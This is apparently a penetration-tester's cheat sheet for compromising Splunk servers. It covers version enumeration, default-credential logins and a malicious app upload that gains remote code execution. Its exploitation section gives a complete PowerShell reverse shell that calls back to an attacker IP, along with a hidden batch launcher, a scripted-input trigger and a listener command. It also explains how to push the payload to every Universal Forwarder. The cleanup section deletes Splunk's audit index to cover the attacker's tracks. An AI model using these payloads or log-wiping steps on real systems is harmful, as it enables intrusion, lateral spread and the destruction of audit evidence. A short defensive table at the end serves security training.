# 👻 Splunk
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ APPS_HUB]]

(Discovery & Exploitation)

> [!TLDR]
> **WHEN:** Targeting enterprise SIEM/log analytics infrastructure (commonly ports 8000, 8089, 9997).
>
> **FLOW:** ENUMERATE VERSION/LICENSE → TEST DEFAULT CREDS / FREE LICENSE → DEPLOY MALICIOUS APP → RCE / EXFILTRATION
>
> **PRIMARY CHECKS:** `/services/server/info`, `admin:changeme`, `inputs.conf` scripted inputs, Universal Forwarder deployment
>
> **GOAL:** Achieve Remote Code Execution (RCE) as `SYSTEM`/`root`, exfiltrate sensitive log data, or pivot laterally via the Universal Forwarder network.

---

## 🎯 OBJECTIVE

Exploit Splunk's architecture to compromise the SIEM infrastructure. By abusing weak authentication (or the unauthenticated Splunk Free license) and the built-in scripted input capabilities, attackers can deploy malicious custom applications that execute reverse shells or exfiltrate data with the highest system privileges.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive port and service scanning
nmap -sV -p 8000,8089,9997 172.16.5.25

# AJP/Splunk-specific Nmap scripts
nmap --script http-enum -p 8000 172.16.5.25
```

## Manual

### Fingerprinting & License Detection

```bash
# Method 1: REST API Version Check (Most Reliable)
curl -s -k "http://172.16.5.25:8089/services/server/info" | grep -oP '<s:key name="version">\K[^<]+'

# Method 2: Web Interface Footer Analysis
curl -s "http://172.16.5.25:8000/" | grep -oP 'Splunk \K[0-9.]+'

# Method 3: Free License Detection (Unauthenticated Access)
curl -s "http://172.16.5.25:8000/en-US/app/launcher/home" | grep -q "Splunk" && echo "[!] CRITICAL: Unauthenticated access (Free License)!"
```

> [!CHECK]  
> **Look for:**
> - Port `8000` (Web UI) or `8089` (REST API) open.
> - Unauthenticated access to `/en-US/app/launcher/home` (indicates Splunk Free license).
> - Default credentials: `admin:changeme`, `admin:admin`, `admin:password`.

---

# 🧭 02 — DECISION TREE

```text
                     SPLUNK IDENTIFIED (8000/8089)
                          │
                          ▼
                 Check Authentication State
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
   Unauthenticated  Default    Strong Auth
   (Free License)   Creds      (Requires further enum)
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
        Gain Admin Access to Web UI
              │
              ▼
        Create Malicious App
        (bin/reverse_shell + inputs.conf)
              │
              ▼
        Package as .tar.gz / .spl
              │
              ▼
        Upload via "Install App from File"
              │
              ▼
        Trigger Scripted Input (RCE)
              │
              ▼
        SYSTEM/root Shell Achieved
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Unauthenticated Access (Splunk Free)

> [!WHEN]  
> The target is running a Splunk Free license, which disables authentication for the web interface.

### EXPLOIT
```bash
# Directly access the management interface
curl -s "http://172.16.5.25:8000/en-US/manager/search/apps/local"

# Proceed directly to Attack Vector 3 (Malicious App Deployment)
```

---

## Attack Vector 2 — Default Credential Abuse

> [!WHEN]  
> The target requires authentication but retains factory-default credentials.

### EXPLOIT
```bash
# Metasploit Brute Force
msfconsole -q
use auxiliary/scanner/http/tomcat_mgr_login # (Wait, wrong module, use splunk)
# Correct module:
use auxiliary/scanner/http/splunk_web_login
set RHOSTS 172.16.5.25
set RPORT 8000
set USERNAME admin
set PASSWORD changeme
run

# Manual cURL Authentication
curl -c cookies.txt -d "username=admin&password=changeme" \
  "http://172.16.5.25:8000/en-US/account/login"
```

---

## Attack Vector 3 — Custom Malicious App Deployment (RCE)

> [!WHEN]  
> You have admin access to the Splunk Web UI. This is the primary RCE vector.

### CHECK
Verify you can access the app installation page:
```bash
curl -b cookies.txt "http://172.16.5.25:8000/en-US/manager/appinstall/_upload"
```

### EXPLOIT (Windows Target Example)
**Step 1: Create App Structure**
```bash
mkdir -p splunk_rce/{bin,default}
```

**Step 2: Create PowerShell Reverse Shell (`bin/shell.ps1`)**
```powershell
$client = New-Object System.Net.Sockets.TCPClient("10.10.14.15",4443);
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);
    $sendback = (iex $data 2>&1 | Out-String );
    $sendback2 = $sendback + "PS " + (pwd).Path + "> ";
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
    $stream.Write($sendbyte,0,$sendbyte.Length);
    $stream.Flush()
};
$client.Close()
```

**Step 3: Create Batch Launcher (`bin/run.bat`)**
```bat
@ECHO OFF
PowerShell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -Command "& '%~dpn0.ps1'"
Exit
```

**Step 4: Configure Scripted Input (`default/inputs.conf`)**
```ini
[script://.\bin\run.bat]
disabled = 0
sourcetype = shell
interval = 10
```

**Step 5: Package the App**
```bash
tar -czf splunk_rce.tar.gz splunk_rce/
```

**Step 6: Upload via Web UI**
1. Navigate to `http://172.16.5.25:8000/en-US/manager/search/apps/local`
2. Click **"Install app from file"**.
3. Upload `splunk_rce.tar.gz` and click **Upload**.
4. The app is automatically enabled, and the script executes within the `interval` (10 seconds).

### EXPLOIT (Linux Target Example)
Use a Python reverse shell in `bin/shell.py` and update `inputs.conf`:
```ini
[script://./bin/shell.py]
disabled = 0
interval = 10
sourcetype = shell
```

---

## Attack Vector 4 — Universal Forwarder Lateral Movement

> [!WHEN]  
> You have compromised the Splunk Deployment Server and want to pivot to all connected endpoints.

### EXPLOIT
1. Place the malicious app directory into `$SPLUNK_HOME/etc/deployment-apps/`.
2. The Deployment Server will automatically push this app to all connected Universal Forwarders.
3. Each Forwarder will execute the scripted input, establishing a reverse shell from every endpoint back to the attacker.

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Start listener
nc -lvnp 4443

# Verify shell context (Windows)
whoami
# Expected: nt authority\system

# Verify shell context (Linux)
whoami
# Expected: root or splunk

# HTB Academy Lab Specific: Read the flag
type C:\loot\flag.txt
# Expected: l00k_ma_no_AutH!
```

> [!SUCCESS]  
> A reverse shell is established with the highest system privileges, confirming successful scripted input abuse.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Splunk logs all app installations and script executions. Operational security requires thorough cleanup.

### Action
```bash
# 1. Undeploy the malicious app via the Web UI
# Navigate to Apps -> Manage Apps -> [Your App] -> Delete

# 2. Remove the uploaded archive from the server (via shell)
rm /opt/splunk/etc/apps/splunk_rce.tar.gz
rm -rf /opt/splunk/etc/apps/splunk_rce/

# 3. Clear Splunk internal audit logs (requires admin access)
curl -k -u admin:changeme "https://172.16.5.25:8089/services/search/jobs" \
  -d search="| delete index=_audit" -X POST
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SPLUNK EXPLOITATION CHAIN
│
├── Enumerate: Nmap (8000, 8089) → REST API version check
├── Authenticate: Free License (no auth) OR Default Creds (admin:changeme)
├── Weaponize: Create app with `bin/reverse_shell` + `default/inputs.conf`
├── Package: `tar -czf app.tar.gz app/`
├── Deploy: Web UI → Manage Apps → Install from file
├── Execute: Wait for `interval` to trigger scripted input
└── Post-Exploit: SYSTEM/root shell → Exfiltrate logs / Pivot via Forwarders
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Payload |
|---|---|
| Version Check | `curl -s -k "http://IP:8089/services/server/info" \| grep version` |
| Free License Check | `curl -s "http://IP:8000/en-US/app/launcher/home" \| grep Splunk` |
| Default Creds | `admin:changeme`, `admin:admin` |
| Package App | `tar -czf malicious.tar.gz malicious_app/` |
| Python Reverse Shell | `import socket,subprocess,os; s=socket.socket(...); os.dup2(s.fileno(),0); ...` |
| PS Reverse Shell | `$client = New-Object System.Net.Sockets.TCPClient("IP",PORT); ...` |
| Inputs.conf Trigger | `[script://.\bin\run.bat]` + `disabled = 0` + `interval = 10` |
| Delete App (API) | `curl -k -u admin:pass -X DELETE "https://IP:8089/services/apps/local/<app_name>"` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Default Credentials | Failed login attempts followed by success | Enforce strong, unique passwords; rotate `changeme` immediately |
| Free License Abuse | Unauthenticated access to `/en-US/app/launcher/home` | Upgrade to Enterprise license; restrict network access to port 8000 |
| Malicious App Upload | Event ID: New app installed via UI; `inputs.conf` modifications | Restrict "Install App" permissions to a dedicated, monitored admin account |
| Scripted Input RCE | Execution of `powershell.exe` or `python.exe` by `splunkd` process | Implement Application Control (WDAC/AppLocker) to block unauthorized scripts in `$SPLUNK_HOME` |
| Forwarder Pivot | Multiple simultaneous outbound connections from forwarders to external IP | Network segmentation; egress filtering on Universal Forwarder subnets |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Splunk is a double-edged sword.** It is designed to collect and execute data from every corner of the enterprise. When you compromise the Deployment Server or the main Indexer, you aren't just getting one shell; you are gaining a distribution mechanism for RCE across the entire infrastructure via Universal Forwarders. Always check the `inputs.conf` of newly uploaded apps—it is the most reliable path to `SYSTEM` or `root`.

> [!TLDR]  
> **1. Enumerate (8000/8089) → 2. Auth Bypass (Free/Default) → 3. Craft Malicious App (`inputs.conf` + Shell) → 4. Package & Upload → 5. Catch Reverse Shell → 6. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ APPS_HUB]]  ·  Manual home → [[README]]

